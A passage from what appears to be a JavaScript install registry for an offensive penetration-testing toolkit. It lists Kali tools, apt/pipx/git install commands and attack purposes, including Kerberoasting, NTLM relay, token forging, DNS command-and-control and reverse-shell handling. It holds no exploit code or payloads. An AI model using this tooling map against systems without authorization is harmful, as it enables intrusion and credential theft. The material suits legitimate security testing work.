/*!
 * obol data - tools-install.js - OBOL.ARSENAL
 * The install/stage registry for the Loadout tab and the generated download-arsenal.sh.
 *
 * This is a faithful port of obol's provisioner slate (the tool cache): the same
 * curated upstream sources, versions, licenses, and detection binaries. obol only
 * *fetches* the tools Kali does NOT ship (the compiled binaries / scripts below); it assumes
 * the apt tooling is already present. We mirror that split exactly:
 *   - `kali`   - ships with a standard Kali install; nothing to fetch (just a [badge]).
 *   - `apt`/`pipx`/`git`/`go` - a one-line install for a tool Kali does not ship by default.
 *   - `stage-win`/`stage-lin`/`material` - a binary/script fetched to the attack box and (for
 *     the Windows ones) staged into the workspace www/ dir to serve to a target.
 *
 * Integrity model (also mirrored, enforced by the generated script, not here): fetch upstream
 * `latest` by default; honor an optional pinned `version` + `sha256`; never fabricate a digest.
 *
 * Keyed by the TOOL-NAME string that moves use in `tool`/`tools` and builders use in `equips[]`,
 * so one lookup joins moves <-> command builders <-> install recipe <-> the pasted-back inventory.
 * `variants` lists every invocation a box might expose for command-rewrite (Loadout Phase 3).
 */
(function (root) {
  'use strict';
  var OBOL = root.OBOL = root.OBOL || {};
  var A = {};

  // -- 1. Kali-default tools - present in a standard Kali install; no fetch. [name, category, os]
  var KALI = [
    ['nmap', 'Recon', 'linux'], ['masscan', 'Recon', 'linux'], ['rustscan', 'Recon', 'linux'],
    ['dig', 'Recon', 'linux'], ['nslookup', 'Recon', 'linux'], ['dnsenum', 'Recon', 'linux'],
    ['dnsrecon', 'Recon', 'linux'], ['onesixtyone', 'Recon', 'linux'], ['snmpwalk', 'Recon', 'linux'],
    ['snmp-check', 'Recon', 'linux'], ['smtp-user-enum', 'Recon', 'linux'], ['swaks', 'Recon', 'linux'],
    ['ike-scan', 'Recon', 'linux'], ['finger', 'Recon', 'linux'], ['ftp', 'Recon', 'linux'],
    ['onesixtyone', 'Recon', 'linux'], ['ldapsearch', 'AD', 'linux'], ['windapsearch', 'AD', 'linux'],
    ['kerbrute', 'AD', 'linux'], ['smbclient', 'AD', 'linux'], ['smbmap', 'AD', 'linux'],
    ['rpcclient', 'AD', 'linux'], ['enum4linux', 'AD', 'linux'], ['enum4linux-ng', 'AD', 'linux'],
    ['nxc', 'AD', 'linux'], ['nltest', 'AD', 'windows'], ['kinit', 'AD', 'linux'], ['klist', 'AD', 'multi'],
    ['responder', 'MITM', 'linux'], ['ntlmrelayx', 'MITM', 'linux'], ['mitm6', 'MITM', 'linux'],
    ['hashcat', 'Cracking', 'multi'], ['john', 'Cracking', 'linux'], ['hashid', 'Cracking', 'linux'],
    ['name-that-hash', 'Cracking', 'linux'], ['gpp-decrypt', 'Cracking', 'linux'], ['psk-crack', 'Cracking', 'linux'],
    ['7z2john', 'Cracking', 'linux'], ['rar2john', 'Cracking', 'linux'], ['zip2john', 'Cracking', 'linux'],
    ['ssh2john', 'Cracking', 'linux'], ['keepass2john', 'Cracking', 'linux'], ['gpg2john', 'Cracking', 'linux'],
    ['hydra', 'Credentials', 'linux'], ['ffuf', 'Web', 'linux'], ['feroxbuster', 'Web', 'linux'],
    ['gobuster', 'Web', 'linux'], ['wfuzz', 'Web', 'linux'], ['nikto', 'Web', 'linux'],
    ['wpscan', 'Web', 'linux'], ['whatweb', 'Web', 'linux'], ['sqlmap', 'Web', 'linux'],
    ['arjun', 'Web', 'linux'], ['wget', 'Support', 'linux'], ['curl', 'Support', 'linux'],
    ['nc', 'Support', 'linux'], ['ncat', 'Support', 'linux'], ['openssl', 'Support', 'linux'],
    ['ssh', 'Lateral', 'linux'], ['sshpass', 'Lateral', 'linux'], ['xfreerdp', 'Lateral', 'linux'],
    ['vncviewer', 'Lateral', 'linux'], ['evil-winrm', 'Lateral', 'linux'], ['proxychains', 'Tunnel', 'linux'],
    ['proxychains4', 'Tunnel', 'linux'], ['sshuttle', 'Tunnel', 'linux'], ['mount', 'Support', 'linux'],
    ['showmount', 'Support', 'linux'], ['mysql', 'Database', 'linux'], ['mariadb', 'Database', 'linux'],
    ['psql', 'Database', 'linux'], ['redis-cli', 'Database', 'linux'], ['mssqlclient.py', 'Database', 'linux'],
    ['impacket-mssqlclient', 'Database', 'linux'], ['bloodhound', 'AD', 'linux'],
    ['bloodhound-python', 'AD', 'linux'], ['sprayhound', 'AD', 'linux'], ['metasploit', 'Exploitation', 'linux'],
    ['msfvenom', 'Exploitation', 'linux'], ['ysoserial', 'Web', 'linux'], ['git-dumper', 'Web', 'linux'],
    ['python3', 'Support', 'multi'], ['java', 'Support', 'multi'],
    ['svn', 'Support', 'linux'], ['penelope', 'Support', 'linux'], ['rlwrap', 'Support', 'linux'],
  ];
  KALI.forEach(function (row) {
    A[row[0]] = { key: row[0], label: row[0], category: row[1], os: row[2], class: 'kali',
      on_kali: true, install: '', canonical: row[0], variants: [row[0]], source: '', license: '', purpose: '' };
  });
  if (A.xfreerdp) {
    A.xfreerdp.variants = ['xfreerdp', 'xfreerdp3'];
  }

  // The whole impacket example suite ships on Kali as `impacket-<tool>`; pip installs expose `<tool>.py`.
  // Linux is case-sensitive and SIX impacket scripts are CamelCase (GetNPUsers.py -> impacket-GetNPUsers),
  // so the probe must look for the real case or it reports core AD tools (Kerberoast/AS-REP/S4U) missing
  // on a box that actually ships them. IMP_CASE maps the lowercase key suffix to its true on-disk case.
  var IMP_CASE = { getnpusers: 'GetNPUsers', getuserspns: 'GetUserSPNs', getst: 'getST',
    gettgt: 'getTGT', raisechild: 'raiseChild', goldenpac: 'goldenPac', 'get-gpppassword': 'Get-GPPPassword' };
  // One entry per tool obol references, each with its invocation variants for command-rewrite + probe.
  [['psexec', 'Lateral'], ['wmiexec', 'Lateral'], ['dcomexec', 'Lateral'], ['secretsdump', 'Credentials'],
   ['getnpusers', 'AD'], ['getuserspns', 'AD'], ['getst', 'AD'], ['gettgt', 'AD'], ['ticketer', 'AD'],
   ['addcomputer', 'AD'], ['rbcd', 'AD'], ['dacledit', 'AD'], ['lookupsid', 'AD'], ['raisechild', 'AD'],
   ['goldenpac', 'AD'], ['smbserver', 'Support'], ['dpapi', 'Credentials'],
   ['smbexec', 'Lateral'], ['changepasswd', 'AD'], ['get-gpppassword', 'Credentials'], ['owneredit', 'AD'], ['smbclient', 'AD']].forEach(function (row) {
    var t = row[0], k = 'impacket-' + t, real = IMP_CASE[t] || t;   // real = the Kali wrapper / script case
    A[k] = { key: k, label: k, category: row[1], os: 'linux', class: 'kali', on_kali: true, install: '',
      canonical: 'impacket-' + real,
      variants: ['impacket-' + real, real + '.py', 'impacket-' + t, t + '.py',
        'python3 /usr/share/doc/python3-impacket/examples/' + real + '.py'],
      source: 'fortra/impacket', license: 'Apache-2.0', purpose: 'impacket ' + real };
    if (real !== t) {
      A['impacket-' + real] = A[k];
    }
  });
  // ntlmrelayx also ships on Kali as `impacket-ntlmrelayx` (the bare name is never on PATH), so probe
  // for the wrapper or a fully-provisioned box reports obol's most-used relay tool as missing.
  if (A.ntlmrelayx) {
    A.ntlmrelayx.canonical = 'impacket-ntlmrelayx';
    A.ntlmrelayx.variants = ['impacket-ntlmrelayx', 'ntlmrelayx', 'ntlmrelayx.py',
      'python3 /usr/share/doc/python3-impacket/examples/ntlmrelayx.py'];
    A.ntlmrelayx.source = 'fortra/impacket'; A.ntlmrelayx.license = 'Apache-2.0';
  }
  // nxc / NetExec: the same tool under several historical names.
  A.nxc.variants = ['nxc', 'netexec', 'crackmapexec', 'cme'];
  A.nxc.source = 'Pennyw0rth/NetExec'; A.nxc.license = 'BSD-2-Clause';
  ['netexec', 'crackmapexec', 'cme'].forEach(function (n) {
    A[n] = { key: n, label: n, category: 'AD', os: 'linux', class: 'kali', on_kali: true, install: '',
      canonical: 'nxc', variants: ['nxc', 'netexec', 'crackmapexec', 'cme'], source: 'Pennyw0rth/NetExec', license: 'BSD-2-Clause', purpose: 'swiss-army SMB/LDAP/WinRM/MSSQL' };
  });

  // -- Don't assume what Kali ships. A fresh default install does NOT carry these (verified against the
  // Kali package catalog, kali.org/tools, not a decked-out box), yet obol's packs use them - so give each a
  // real install recipe. The setup script already runs every installer have-guarded (present -> skip,
  // missing -> install), so wiring a recipe turns "silently assumed present" into "installed if absent".
  function reclass(key, patch) { if (A[key]) Object.assign(A[key], patch); }
  // apt packages Kali publishes (install-if-missing; present on a decked-out box, apt-fetched on a bare one)
  [['rustscan', 'rustscan'], ['mitm6', 'mitm6'], ['enum4linux-ng', 'enum4linux-ng'], ['arjun', 'arjun'],
   ['name-that-hash', 'name-that-hash'], ['sprayhound', 'sprayhound'], ['penelope', 'penelope'],
   ['sshpass', 'sshpass'], ['sshuttle', 'sshuttle'], ['ncat', 'ncat'], ['rlwrap', 'rlwrap'],
   ['kinit', 'krb5-user'], ['klist', 'krb5-user'],
   ['feroxbuster', 'feroxbuster'], ['gobuster', 'gobuster'], ['bloodhound-python', 'bloodhound.py'],
   ['redis-cli', 'redis-tools'], ['finger', 'finger']].forEach(function (r) {
    reclass(r[0], { class: 'apt', on_kali: false, install: 'sudo apt install -y ' + r[1], bins: [r[0]], source: 'kali/' + r[1] });
  });
  reclass('name-that-hash', { bins: ['name-that-hash', 'nth'], variants: ['name-that-hash', 'nth'] });
  reclass('bloodhound-python', { bins: ['bloodhound-python', 'bloodhound-ce-python'], variants: ['bloodhound-python', 'bloodhound-ce-python'] });
  reclass('penelope', { purpose: 'shell handler, auto PTY upgrade, session management, logging + file transfer (catch your reverse shells here)' });
  // pipx (no Kali package)
  reclass('git-dumper', { class: 'pipx', on_kali: false, install: 'pipx install git-dumper', bins: ['git-dumper'], source: 'arthaud/git-dumper', license: 'MIT' });
  // git run-from-repo (python; no Kali package) - cloned to ~/tools, invoked as windapsearch.py
  reclass('windapsearch', { class: 'git', on_kali: false, install: 'git clone https://github.com/ropnop/windapsearch ~/tools/windapsearch',
    bins: ['windapsearch.py'], canonical: 'windapsearch.py', variants: ['windapsearch.py', 'windapsearch'], source: 'ropnop/windapsearch', license: 'MIT' });
  // release binary -> ~/.local/bin (Go tool, no Kali package)
  reclass('kerbrute', { class: 'release-bin', on_kali: false, gh_repo: 'ropnop/kerbrute', gh_asset: 'kerbrute_linux_amd64$',
    bins: ['kerbrute'], canonical: 'kerbrute', dest: 'kerbrute', install: '', source: 'ropnop/kerbrute', license: 'Apache-2.0' });
  // nltest runs on the TARGET (a Windows domain command), never on your Kali box - class it builtin like the
  // other target-side commands (cmd/powershell/wmic/reg) so it isn't probed and doesn't drag "ready" to 154/155.
  reclass('nltest', { class: 'builtin' });
  // name-only fixes - genuinely present on a default Kali, obol just probed the wrong name
  reclass('metasploit', { canonical: 'msfconsole', variants: ['msfconsole', 'msfvenom'] });        // metasploit-framework ships msfconsole
  reclass('mssqlclient.py', { canonical: 'impacket-mssqlclient', variants: ['impacket-mssqlclient', 'mssqlclient.py'] });  // alias of the impacket wrapper
  // BloodHound GUI: obol does the analysis on-site and never invokes the GUI, but offer it if the box lacks
  // it. have-guarded, so it only installs (and pulls neo4j) when actually absent.
  reclass('bloodhound', { class: 'apt', on_kali: false, install: 'sudo apt install -y bloodhound', bins: ['bloodhound', 'bloodhound-cli'], variants: ['bloodhound', 'bloodhound-cli'], source: 'kali/bloodhound', purpose: 'BloodHound GUI (optional, obol analyses collection data on-site)' });
  // ysoserial: Java deserialization payload generator used by the web lane (java -jar ysoserial.jar).
  // One jar, Java already present - fetch + cache it like any other material.
  reclass('ysoserial', { class: 'material', on_kali: false, gh_repo: 'frohoff/ysoserial', gh_asset: 'ysoserial.*\\.jar$', dest: 'ysoserial.jar', bins: ['ysoserial.jar'], canonical: 'ysoserial', source: 'frohoff/ysoserial', license: 'MIT', purpose: 'Java deserialization payload generator (gadget chains)' });

  // -- 2. Not on Kali by default - a one-line install. (pipx/git/go: the AD tools Kali omits.)
  var INSTALL = [
    { key: 'certipy', label: 'Certipy', category: 'AD', os: 'linux', class: 'pipx',
      install: 'pipx install certipy-ad', canonical: 'certipy', variants: ['certipy', 'certipy-ad'],
      source: 'ly4k/Certipy', license: 'MIT', purpose: 'AD CS enumeration + ESC abuse' },
    { key: 'bloodyad', label: 'bloodyAD', category: 'AD', os: 'linux', class: 'pipx',
      install: 'pipx install bloodyAD', canonical: 'bloodyad', variants: ['bloodyad', 'bloodyAD'],
      source: 'CravateRouge/bloodyAD', license: 'MIT', purpose: 'direct LDAP object/ACL manipulation' },
    { key: 'coercer', label: 'Coercer', category: 'AD', os: 'linux', class: 'pipx',
      install: 'pipx install coercer', canonical: 'coercer', variants: ['coercer', 'Coercer'],
      source: 'p0dalirius/Coercer', license: 'GPL-2.0', purpose: 'multi-method authentication coercion' },
    { key: 'pywhisker', label: 'pyWhisker', category: 'AD', os: 'linux', class: 'pipx',
      install: 'pipx install pywhisker', canonical: 'pywhisker', variants: ['pywhisker', 'pyWhisker'],
      source: 'ShutdownRepo/pywhisker', license: 'MIT', purpose: 'msDS-KeyCredentialLink (shadow credentials)' },
    { key: 'targetedkerberoast', label: 'targetedKerberoast', category: 'AD', os: 'linux', class: 'git',
      install: 'git clone https://github.com/ShutdownRepo/targetedKerberoast ~/tools/targetedKerberoast',
      canonical: 'targetedKerberoast.py', variants: ['targetedkerberoast', 'targetedKerberoast.py'],
      source: 'ShutdownRepo/targetedKerberoast', license: 'Apache-2.0', purpose: 'add-SPN -> roast an ACL-controlled user' },
    { key: 'sccmhunter', label: 'SCCMHunter', category: 'AD', os: 'linux', class: 'git',
      install: 'git clone https://github.com/garrettfoster13/sccmhunter ~/tools/sccmhunter && pipx install ~/tools/sccmhunter',
      canonical: 'sccmhunter', variants: ['sccmhunter', 'sccmhunter.py'],
      source: 'garrettfoster13/sccmhunter', license: 'MIT', purpose: 'SCCM/MECM recon + takeover' },
    { key: 'pygpoabuse', label: 'pyGPOAbuse', category: 'AD', os: 'linux', class: 'git',
      install: 'git clone https://github.com/Hackndo/pyGPOAbuse ~/tools/pyGPOAbuse',
      canonical: 'pygpoabuse', variants: ['pygpoabuse', 'pygpoabuse.py'],
      source: 'Hackndo/pyGPOAbuse', license: 'MIT', purpose: 'GPO edit-rights -> scheduled task' },
    { key: 'zerologon-scan', label: 'zerologon (tester)', category: 'AD', os: 'linux', class: 'git',
      install: 'git clone https://github.com/bvcyber/CVE-2020-1472 ~/tools/CVE-2020-1472',
      canonical: 'zerologon-scan', variants: ['zerologon-scan', 'zerologon_tester.py'],
      source: 'bvcyber/CVE-2020-1472', license: 'MIT', purpose: 'safe Zerologon vulnerability check' },
    // APT tools
    { key: 'odat', label: 'odat', category: 'Database', os: 'linux', class: 'apt',
      install: 'sudo apt install -y odat', bins: ['odat'], canonical: 'odat', variants: ['odat'],
      source: 'kali/odat', license: 'GPL-2.0', purpose: 'Oracle Database Attacking Tool (SID guess, auth, RCE)' },
    { key: 'mdb-tables', label: 'mdb-tables', category: 'Database', os: 'linux', class: 'apt',
      install: 'sudo apt install -y mdbtools', bins: ['mdb-tables'], canonical: 'mdb-tables', variants: ['mdb-tables'],
      source: 'kali/mdbtools', license: 'LGPL-2.0', purpose: 'Microsoft Access (.mdb) table and data extractor' },
    { key: 'mdb-export', label: 'mdb-export', category: 'Database', os: 'linux', class: 'apt',
      install: 'sudo apt install -y mdbtools', bins: ['mdb-export'], canonical: 'mdb-export', variants: ['mdb-export'],
      source: 'kali/mdbtools', license: 'LGPL-2.0', purpose: 'Microsoft Access (.mdb) table and data extractor' },
    { key: 'mdb-sql', label: 'mdb-sql', category: 'Database', os: 'linux', class: 'apt',
      install: 'sudo apt install -y mdbtools', bins: ['mdb-sql'], canonical: 'mdb-sql', variants: ['mdb-sql'],
      source: 'kali/mdbtools', license: 'LGPL-2.0', purpose: 'Microsoft Access (.mdb) table and data extractor' },
    { key: 'cisco-decrypt', label: 'cisco-decrypt', category: 'Cracking', os: 'linux', class: 'apt',
      install: 'sudo apt install -y vpnc', bins: ['cisco-decrypt'], canonical: 'cisco-decrypt', variants: ['cisco-decrypt'],
      source: 'kali/vpnc', license: 'GPL-2.0', purpose: 'Decrypt Cisco Type 7 passwords' },
    { key: 'fcrackzip', label: 'fcrackzip', category: 'Cracking', os: 'linux', class: 'apt',
      install: 'sudo apt install -y fcrackzip', bins: ['fcrackzip'], canonical: 'fcrackzip', variants: ['fcrackzip'],
      source: 'kali/fcrackzip', license: 'GPL-2.0', purpose: 'Fast dictionary and brute-force recovery for encrypted ZIP archives' },
    { key: 'cewl', label: 'cewl', category: 'Cracking', os: 'linux', class: 'apt',
      install: 'sudo apt install -y cewl', bins: ['cewl'], canonical: 'cewl', variants: ['cewl'],
      source: 'kali/cewl', license: 'GPL-2.0', purpose: 'Spider a website to generate a custom wordlist' },
    { key: 'davtest', label: 'davtest', category: 'Web', os: 'linux', class: 'apt',
      install: 'sudo apt install -y davtest', bins: ['davtest'], canonical: 'davtest', variants: ['davtest'],
      source: 'kali/davtest', license: 'GPL-3.0', purpose: 'Test WebDAV servers for uploadable executable file types' },
    { key: 'cadaver', label: 'cadaver', category: 'Web', os: 'linux', class: 'apt',
      install: 'sudo apt install -y cadaver', bins: ['cadaver'], canonical: 'cadaver', variants: ['cadaver'],
      source: 'kali/cadaver', license: 'GPL-2.0', purpose: 'Interactive command-line WebDAV client' },
    { key: 'eyewitness', label: 'eyewitness', category: 'Web', os: 'linux', class: 'apt',
      install: 'sudo apt install -y eyewitness', bins: ['eyewitness'], canonical: 'eyewitness', variants: ['eyewitness'],
      source: 'kali/eyewitness', license: 'GPL-3.0', purpose: 'Screenshot and fingerprint web services at scale' },
    { key: 'exiftool', label: 'exiftool', category: 'Web', os: 'linux', class: 'apt',
      install: 'sudo apt install -y libimage-exiftool-perl', bins: ['exiftool'], canonical: 'exiftool', variants: ['exiftool'],
      source: 'kali/libimage-exiftool-perl', license: 'Perl', purpose: 'Read/write file metadata and craft polyglot image payloads' },
    { key: 'searchsploit', label: 'searchsploit', category: 'Exploitation', os: 'linux', class: 'apt',
      install: 'sudo apt install -y exploitdb', bins: ['searchsploit'], canonical: 'searchsploit', variants: ['searchsploit'],
      source: 'kali/exploitdb', license: 'GPL-2.0', purpose: 'Offline Exploit-DB search and mirror tool' },
    { key: 'ipmitool', label: 'ipmitool', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y ipmitool', bins: ['ipmitool'], canonical: 'ipmitool', variants: ['ipmitool'],
      source: 'kali/ipmitool', license: 'BSD-3-Clause', purpose: 'IPMI/BMC management and cipher-0 / RAKP hash extraction' },
    { key: 'faketime', label: 'faketime', category: 'Support', os: 'linux', class: 'apt',
      install: 'sudo apt install -y faketime', bins: ['faketime'], canonical: 'faketime', variants: ['faketime'],
      source: 'kali/faketime', license: 'GPL-2.0', purpose: 'Run a command with a forged system clock (bypass KRB_AP_ERR_SKEW)' },
    { key: 'rdate', label: 'rdate', category: 'Support', os: 'linux', class: 'apt',
      install: 'sudo apt install -y rdate', bins: ['rdate'], canonical: 'rdate', variants: ['rdate'],
      source: 'kali/rdate', license: 'BSD', purpose: 'Query remote host clock read-only (rdate -n -p) to compute faketime skew offset' },
    { key: 'dos2unix', label: 'dos2unix', category: 'Support', os: 'linux', class: 'apt',
      install: 'sudo apt install -y dos2unix', bins: ['dos2unix'], canonical: 'dos2unix', variants: ['dos2unix'],
      source: 'kali/dos2unix', license: 'FreeBSD', purpose: 'Strip Windows CRLF line endings from shell and exploit scripts' },
    { key: 'guestmount', label: 'guestmount', category: 'Support', os: 'linux', class: 'apt',
      install: 'sudo apt install -y libguestfs-tools', bins: ['guestmount'], canonical: 'guestmount', variants: ['guestmount'],
      source: 'kali/libguestfs-tools', license: 'GPL-2.0', purpose: 'Mount VHD/VHDX/VMDK disk images to extract SAM/SYSTEM hives' },
    { key: 'pdftotext', label: 'pdftotext', category: 'Support', os: 'linux', class: 'apt',
      install: 'sudo apt install -y poppler-utils', bins: ['pdftotext'], canonical: 'pdftotext', variants: ['pdftotext'],
      source: 'kali/poppler-utils', license: 'GPL-2.0', purpose: 'Extract searchable text from generated or looted PDF files' },
    { key: 'xdotool', label: 'xdotool', category: 'Support', os: 'linux', class: 'apt',
      install: 'sudo apt install -y xdotool', bins: ['xdotool'], canonical: 'xdotool', variants: ['xdotool'],
      source: 'kali/xdotool', license: 'BSD-3-Clause', purpose: 'Simulate X11 keystrokes and mouse actions against open displays or VNC' },
    { key: 'xwd', label: 'xwd', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y x11-apps', bins: ['xwd'], canonical: 'xwd', variants: ['xwd'],
      source: 'kali/x11-apps', license: 'MIT', purpose: 'Capture screenshots from an unauthenticated X11 display' },
    { key: 'zabbix_get', label: 'zabbix_get', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y zabbix-get', bins: ['zabbix_get'], canonical: 'zabbix_get', variants: ['zabbix_get'],
      source: 'kali/zabbix-get', license: 'GPL-2.0', purpose: 'Query Zabbix agent items and trigger remote system.run commands' },
    { key: 'memcstat', label: 'memcstat', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y libmemcached-tools', bins: ['memcstat'], canonical: 'memcstat', variants: ['memcstat'],
      source: 'kali/libmemcached-tools', license: 'BSD-3-Clause', purpose: 'Dump stats and keys from an exposed Memcached instance' },
    { key: 'telnet', label: 'telnet', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y telnet', bins: ['telnet'], canonical: 'telnet', variants: ['telnet'],
      source: 'kali/telnet', license: 'BSD', purpose: 'Connect to raw TCP services, Telnet daemons, and SMTP servers' },
    { key: 'tftp', label: 'tftp', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y tftp-hpa', bins: ['tftp'], canonical: 'tftp', variants: ['tftp'],
      source: 'kali/tftp-hpa', license: 'BSD', purpose: 'UDP Trivial File Transfer Protocol client' },
    { key: 'rlogin', label: 'rlogin', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y rsh-redone-client', bins: ['rlogin', 'rsh-redone-rlogin'], canonical: 'rlogin', variants: ['rlogin', 'rsh-redone-rlogin'],
      source: 'kali/rsh-redone-client', license: 'BSD', purpose: 'Legacy Berkeley r-services remote login client' },
    { key: 'rsh', label: 'rsh', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y rsh-redone-client', bins: ['rsh', 'rsh-redone-rsh'], canonical: 'rsh', variants: ['rsh', 'rsh-redone-rsh'],
      source: 'kali/rsh-redone-client', license: 'BSD', purpose: 'Legacy Berkeley r-services remote login client' },
    { key: 'rwho', label: 'rwho', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y rwho', bins: ['rwho'], canonical: 'rwho', variants: ['rwho'],
      source: 'kali/rwho', license: 'BSD', purpose: 'List logged-in users announced over legacy rwho broadcasts' },
    { key: 'dnscat2', label: 'dnscat2', category: 'Tunnel', os: 'linux', class: 'apt',
      install: 'sudo apt install -y dnscat2', bins: ['dnscat', 'dnscat2'], canonical: 'dnscat2', variants: ['dnscat2', 'dnscat'],
      source: 'kali/dnscat2', license: 'BSD-2-Clause', purpose: 'Encrypted command-and-control and tunneling over DNS queries' },
    { key: 'iodine', label: 'iodine', category: 'Tunnel', os: 'linux', class: 'apt',
      install: 'sudo apt install -y iodine', bins: ['iodine', 'iodined'], canonical: 'iodine', variants: ['iodine', 'iodined'],
      source: 'kali/iodine', license: 'ISC', purpose: 'IPv4-over-DNS tunnel for restrictive egress networks' },
    { key: 'gdb', label: 'gdb', category: 'Exploitation', os: 'linux', class: 'apt',
      install: 'sudo apt install -y gdb', bins: ['gdb'], canonical: 'gdb', variants: ['gdb'],
      source: 'kali/gdb', license: 'GPL-3.0', purpose: 'GNU Debugger for local binary analysis and remote gdbserver RCE' },
    { key: 'gcc', label: 'gcc', category: 'Exploitation', os: 'linux', class: 'apt',
      install: 'sudo apt install -y gcc', bins: ['gcc'], canonical: 'gcc', variants: ['gcc'],
      source: 'kali/gcc', license: 'GPL-3.0', purpose: 'GNU C compiler for building local kernel and LD_PRELOAD exploits' },
    { key: 'ltrace', label: 'ltrace', category: 'Linux enum', os: 'linux', class: 'apt',
      install: 'sudo apt install -y ltrace', bins: ['ltrace'], canonical: 'ltrace', variants: ['ltrace'],
      source: 'kali/ltrace', license: 'GPL-2.0', purpose: 'Trace dynamic library calls to spot hijackable paths and secrets' },
    { key: '7z', label: '7z', category: 'Support', os: 'linux', class: 'apt',
      install: 'sudo apt install -y p7zip-full', bins: ['7z'], canonical: '7z', variants: ['7z'],
      source: 'kali/p7zip-full', license: 'LGPL-2.1', purpose: 'Extract 7z, ZIP, ISO, VHD, and WIM archives' },
    { key: 'sqlite3', label: 'sqlite3', category: 'Database', os: 'linux', class: 'apt',
      install: 'sudo apt install -y sqlite3', bins: ['sqlite3'], canonical: 'sqlite3', variants: ['sqlite3'],
      source: 'kali/sqlite3', license: 'Public Domain', purpose: 'Inspect and dump SQLite database files' },
    { key: 'rsync', label: 'rsync', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y rsync', bins: ['rsync'], canonical: 'rsync', variants: ['rsync'],
      source: 'kali/rsync', license: 'GPL-3.0', purpose: 'List and sync exposed rsync modules' },
    { key: 'smbpasswd', label: 'smbpasswd', category: 'AD', os: 'linux', class: 'apt',
      install: 'sudo apt install -y samba-common-bin', bins: ['smbpasswd'], canonical: 'smbpasswd', variants: ['smbpasswd'],
      source: 'kali/samba-common-bin', license: 'GPL-3.0', purpose: 'Change a Windows/Samba password remotely over SMB' },
    { key: 'snmpbulkwalk', label: 'snmpbulkwalk', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y snmp', bins: ['snmpbulkwalk'], canonical: 'snmpbulkwalk', variants: ['snmpbulkwalk'],
      source: 'kali/snmp', license: 'BSD', purpose: 'Fast bulk walk of SNMP MIB trees' },
    { key: 'snmpset', label: 'snmpset', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y snmp', bins: ['snmpset'], canonical: 'snmpset', variants: ['snmpset'],
      source: 'kali/snmp', license: 'BSD', purpose: 'Write SNMP MIB variables over RW community strings (numeric OIDs work out of the box on stock Kali; pair with snmp-mibs-downloader for named MIB OIDs)' },
    { key: 'snmp-mibs-downloader', label: 'snmp-mibs-downloader', category: 'Recon', os: 'linux', class: 'apt',
      install: 'sudo apt install -y snmp-mibs-downloader', bins: ['/usr/share/snmp/mibs/ietf/SNMPv2-MIB'], canonical: 'snmp-mibs-downloader', variants: ['/usr/share/snmp/mibs/ietf/SNMPv2-MIB', '/var/lib/mibs/ietf/SNMPv2-MIB', 'download-mibs'],
      source: 'kali/snmp-mibs-downloader', license: 'BSD', purpose: 'Optional IETF SNMP MIB files so snmpwalk/snmpset translate numeric OIDs into readable names' },
    { key: 'kdestroy', label: 'kdestroy', category: 'AD', os: 'linux', class: 'apt',
      install: 'sudo apt install -y krb5-user', bins: ['kdestroy'], canonical: 'kdestroy', variants: ['kdestroy'],
      source: 'kali/krb5-user', license: 'MIT', purpose: 'Purge cached Kerberos tickets from the active ccache' },
    { key: 'pykeepass', label: 'pykeepass', category: 'Credentials', os: 'linux', class: 'apt',
      install: 'sudo apt install -y python3-pykeepass', py_mods: ['pykeepass'], bins: ['pykeepass'], canonical: 'pykeepass', variants: ['pykeepass'],
      source: 'kali/python3-pykeepass', license: 'GPL-3.0', purpose: 'Python library for reading KeePass .kdbx databases' },
    { key: 'pymongo', label: 'python3-pymongo', category: 'Database', os: 'linux', class: 'apt',
      install: 'sudo apt install -y python3-pymongo', py_mods: ['pymongo'], bins: ['pymongo'], canonical: 'pymongo', variants: ['pymongo'],
      source: 'kali/python3-pymongo', license: 'Apache-2.0', purpose: 'Python MongoDB client driver used by mongo-enum one-liners' },
    { key: 'pyjwt', label: 'python3-jwt', category: 'Web', os: 'linux', class: 'apt',
      install: 'sudo apt install -y python3-jwt', py_mods: ['jwt'], bins: ['jwt'], canonical: 'jwt', variants: ['jwt'],
      source: 'kali/python3-jwt', license: 'MIT', purpose: 'Python JWT library (import jwt) for forging HS256/none/confusion tokens' },
    { key: 'mingw-w64', label: 'mingw-w64', category: 'Exploitation', os: 'linux', class: 'apt',
      install: 'sudo apt install -y mingw-w64', bins: ['x86_64-w64-mingw32-gcc', 'i686-w64-mingw32-gcc'], canonical: 'x86_64-w64-mingw32-gcc', variants: ['x86_64-w64-mingw32-gcc', 'i686-w64-mingw32-gcc'],
      source: 'kali/mingw-w64', license: 'GPL-3.0', purpose: 'Cross-compile Windows C/C++ exploits (.exe/.dll) from Kali' },
    { key: 'gcc-multilib', label: 'gcc-multilib', category: 'Exploitation', os: 'linux', class: 'apt',
      install: 'sudo apt install -y gcc-multilib', bins: ['/usr/include/gnu/stubs-32.h'], canonical: 'gcc-multilib', variants: ['/usr/include/gnu/stubs-32.h', '/usr/include/x86_64-linux-gnu/gnu/stubs-32.h', '/usr/lib32/crt1.o'],
      source: 'kali/gcc-multilib', license: 'GPL-3.0', purpose: '32-bit (-m32) C compilation headers and libraries on 64-bit Kali' },
    { key: '2to3', label: '2to3 (fissix)', category: 'Exploitation', os: 'linux', class: 'apt',
      install: 'sudo apt install -y python3-fissix', bins: ['2to3'], canonical: '2to3', variants: ['2to3'],
      source: 'kali/python3-fissix', license: 'PSF-2.0', purpose: 'Convert legacy Python 2 Exploit-DB scripts to Python 3 (fissix lib2to3 backport)' },
    { key: 'python3-venv', label: 'python3-venv', category: 'Support', os: 'linux', class: 'apt',
      install: 'sudo apt install -y python3-venv', py_mods: ['venv', 'ensurepip'], bins: ['ensurepip'], canonical: 'ensurepip', variants: ['ensurepip'],
      source: 'kali/python3-venv', license: 'PSF-2.0', purpose: 'Python virtual environment support (python3 -m venv) for isolated exploit deps' },
